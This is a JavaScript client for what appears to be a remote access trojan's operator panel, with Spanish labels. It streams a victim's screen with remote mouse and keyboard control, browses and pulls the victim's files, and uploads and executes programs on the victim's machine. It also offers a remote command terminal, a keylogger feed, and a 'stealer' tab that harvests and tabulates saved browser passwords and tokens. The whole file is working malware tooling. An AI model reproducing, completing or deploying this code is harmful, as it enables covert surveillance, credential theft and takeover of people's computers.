// <<WU
const SID = document.body.dataset.sid;
const $ = s => document.querySelector(s);
const $$ = s => [...document.querySelectorAll(s)];
let ws = null, live = false, ctrl = false, fps = 8, q = 55, t0 = 0;
const scr = $("#scr"), ctx = scr.getContext("2d");

function log(kind, text) {
  const el = document.createElement("div");
  el.className = "l " + kind;
  el.textContent = `[${new Date().toLocaleTimeString()}] ${text}`;
  $("#log").prepend(el);
  while ($("#log").children.length > 400) $("#log").lastChild.remove();
}

async function api(path, opts = {}) {
  const r = await fetch(path, { headers: { "Content-Type": "application/json" }, ...opts });
  if (r.status === 401) { location = "/login"; return null; }
  return r.json().catch(() => null);
}

function connect() {
  const proto = location.protocol === "https:" ? "wss" : "ws";
  ws = new WebSocket(`${proto}://${location.host}/ws/op/${SID}`);
  ws.onopen = () => { $("#ws").textContent = "online"; $("#ws").className = "ok"; };
  ws.onclose = () => { $("#ws").textContent = "offline"; $("#ws").className = ""; setTimeout(connect, 2500); };
  ws.onmessage = e => {
    let m; try { m = JSON.parse(e.data); } catch { return; }
    if (m.type === "frame") {
      const img = new Image();
      img.onload = () => { scr.width = img.width; scr.height = img.height; ctx.drawImage(img, 0, 0); };
      img.src = "data:image/jpeg;base64," + m.data;
      if (t0) { $("#lat").textContent = (Date.now() - t0) + "ms"; t0 = 0; }
    } else if (m.type === "keylog") { log("kl", m.data); }
    else if (m.type === "event") { log(m.kind || "info", m.text); }
  };
}
connect();

function send(o) { if (ws && ws.readyState === 1) ws.send(JSON.stringify(o)); }

// ---- desktop
$("#live").onclick = () => { live = !live; send(live ? "start" : "stop"); $("#live").classList.toggle("acc", live); };
$("#ctrl").onclick = () => { ctrl = !ctrl; $("#ctrl").classList.toggle("acc", ctrl); scr.focus(); };
$("#fps").oninput = e => { fps = +e.target.value; $("#fpsv").textContent = fps; };
$("#q").oninput = e => { q = +e.target.value; $("#qv").textContent = q; };

scr.onmousemove = e => {
  if (!ctrl || !live) return;
  const r = scr.getBoundingClientRect();
  send({ t: "mouse", x: (e.clientX - r.left) / r.width, y: (e.clientY - r.top) / r.height });
};
scr.onmousedown = e => { if (ctrl && live) { send({ t: "click", b: e.button }); e.preventDefault(); } };
scr.oncontextmenu = e => e.preventDefault();
scr.onwheel = e => { if (ctrl && live) { send({ t: "wheel", d: e.deltaY > 0 ? -1 : 1 }); e.preventDefault(); } };
scr.onkeydown = e => {
  if (!ctrl || !live) return;
  e.preventDefault();
  if (e.key.length === 1) send({ t: "key", vk: e.key.toUpperCase().charCodeAt(0) });
  else if (e.key === "Enter") send({ t: "key", vk: 13 });
  else if (e.key === "Backspace") send({ t: "key", vk: 8 });
  else if (e.key === "Tab") send({ t: "key", vk: 9 });
  else if (e.key === "Escape") send({ t: "key", vk: 27 });
  else if (e.key === " ") send({ t: "key", vk: 32 });
  else if (e.key.startsWith("Arrow")) send({ t: "key", vk: { ArrowLeft: 37, ArrowUp: 38, ArrowRight: 39, ArrowDown: 40 }[e.key] });
};

// ---- tabs
$$(".rtab").forEach(b => b.onclick = () => {
  $$(".rtab").forEach(x => x.classList.remove("on"));
  $$(".pane").forEach(x => x.classList.remove("on"));
  b.classList.add("on");
  $("#p-" + b.dataset.tab).classList.add("on");
  if (b.dataset.tab === "log") log("info", "log abierto");
  if (b.dataset.tab === "files") loadFiles();
});

// ---- files
async function task(type, cmd) { return api(`/api/session/${SID}/task`, { method: "POST", body: JSON.stringify({ type, cmd }) }); }

async function loadFiles() {
  const p = $("#cwd").value || ".";
  await task("listdir", p);
  const rows = await api(`/api/session/${SID}/tasks`);
  const last = rows && rows.find(r => r.type === "listdir");
  const box = $("#flist"); box.innerHTML = "";
  if (!last) return;
  (last.output || "").split("\n").filter(Boolean).forEach(line => {
    const m = line.match(/^(\d{2}\/\d{2}\/\d{4})\s+(\d{2}:\d{2})\s+([\d,]+|<DIR>)\s+(.+)$/);
    const el = document.createElement("div");
    el.className = "fitem";
    const name = m ? m[4] : line;
    const size = m ? m[3] : "";
    el.innerHTML = `<span class="fname">${name}</span><span class="fsize">${size}</span>`;
    el.onclick = () => {
      const full = p.replace(/[\\/]+$/, "") + "\\" + name;
      if (size === "<DIR>") { $("#cwd").value = full; loadFiles(); }
      else { $("#cwd").value = p; api(`/api/session/${SID}/fetch`, { method: "POST", body: JSON.stringify({ path: full }) }); log("info", "pull " + full); }
    };
    el.oncontextmenu = async e => {
      e.preventDefault();
      const full = p.replace(/[\\/]+$/, "") + "\\" + name;
      if (confirm(`Ejecutar ${name}?`)) { await api(`/api/session/${SID}/exec`, { method: "POST", body: JSON.stringify({ path: full }) }); log("exec", full); }
    };
    box.appendChild(el);
  });
}
$("#go").onclick = loadFiles;
$("#up").onclick = () => { $("#cwd").value = $("#cwd").value.replace(/[\\/][^\\/]+$/, "") || "."; loadFiles(); };
$("#mkdir").onclick = async () => { const n = prompt("nombre carpeta"); if (n) { await task("mkdir", $("#cwd").value + "\\" + n); loadFiles(); } };
$("#pick").onclick = () => $("#ufile").click();
$("#ufile").onchange = async () => {
  const f = $("#ufile").files[0]; if (!f) return;
  const fd = new FormData(); fd.append("path", $("#upath").value); fd.append("file", f);
  const r = await fetch(`/api/session/${SID}/upload2`, { method: "POST", body: fd });
  const j = await r.json();
  log("upload", `${f.name} -> ${j.target} (${j.chunks} chunks)`);
  $("#cwd").value = j.target.replace(/[\\/][^\\/]+$/, "");
  loadFiles();
};
$("#runlast").onclick = async () => {
  const f = $("#ufile").files[0]; if (!f) return log("err", "nada subido");
  const p = ($("#upath").value || $("#cwd").value).replace(/[\\/]+$/, "") + "\\" + f.name;
  await api(`/api/session/${SID}/exec`, { method: "POST", body: JSON.stringify({ path: p }) });
  log("exec", p);
};
$("#pulls").onclick = async () => {
  const rows = await api(`/api/session/${SID}/files`) || [];
  $("#pullsbox").innerHTML = rows.map(r =>
    `<div class="fitem"><span class="fname">${r.name}</span><span class="fsize">${r.status}</span>` +
    (r.status === "done" ? `<a class="dl" href="/api/session/${SID}/file/${r.id}">↓</a>` : "") + `</div>`).join("");
};

// ---- terminal
$("#tform").onsubmit = async e => {
  e.preventDefault();
  const cmd = $("#tcmd").value.trim(); if (!cmd) return;
  $("#tcmd").value = "";
  const d = document.createElement("div"); d.className = "tl cmd"; d.textContent = "» " + cmd; $("#term").appendChild(d);
  await task($("#tsel").value, cmd);
  setTimeout(async () => {
    const rows = await api(`/api/session/${SID}/tasks`);
    const t = rows && rows[0];
    const o = document.createElement("div"); o.className = "tl out"; o.textContent = (t && t.output) || "(sin salida)";
    $("#term").appendChild(o); $("#term").scrollTop = 1e9;
  }, 1600);
};

// ---- stealer
$("#stealrun").onclick = async () => {
  $("#sstate").textContent = "recolectando…";
  await task("steal", "");
  setTimeout(async () => {
    const rows = await api(`/api/session/${SID}/steal`) || [];
    $("#sout").innerHTML = rows.map(d => {
      const items = (d.data && d.data.items) || [];
      const rowsHtml = items.slice(0, 200).map(i =>
        `<tr><td>${i.browser || i.app || ""}</td><td class="u">${i.url || i.host || ""}</td>` +
        `<td>${i.user || ""}</td><td class="p">${i.pass || i.value || i.token || ""}</td></tr>`).join("");
      return `<div class="card"><h3>${d.kind} <span>${items.length}</span></h3>` +
             `<table><tr><th>app</th><th>url</th><th>user</th><th>pass</th></tr>${rowsHtml}</table></div>`;
    }).join("");
    $("#sstate").textContent = "listo";
  }, 3000);
};

// ---- troll
$$("[data-a]").forEach(b => b.onclick = async () => {
  const body = { action: b.dataset.a };
  if (b.dataset.on !== undefined) body.on = b.dataset.on === "1";
  if (b.dataset.up !== undefined) body.up = b.dataset.up === "1";
  if (b.dataset.a === "open_url") body.url = $("#turl").value;
  if (b.dataset.a === "msgbox") body.text = $("#tmsg").value;
  if (b.dataset.a === "wallpaper") body.path = $("#twall").value;
  await api(`/api/session/${SID}/troll`, { method: "POST", body: JSON.stringify(body) });
  log("troll", b.dataset.a);
});
$$("[data-task]").forEach(b => b.onclick = () => task(b.dataset.task, ""));

// ---- keylog / poll
$("#klstart") && ($("#klstart").onclick = () => task("keylog_toggle", ""));
setInterval(async () => {
  const rows = await api(`/api/session/${SID}/tasks`);
  if (rows && rows[0]) {
    if (rows[0].type === "troll" || rows[0].type === "file_exec") $("#tout").textContent = rows[0].output || "";
  }
}, 4000);
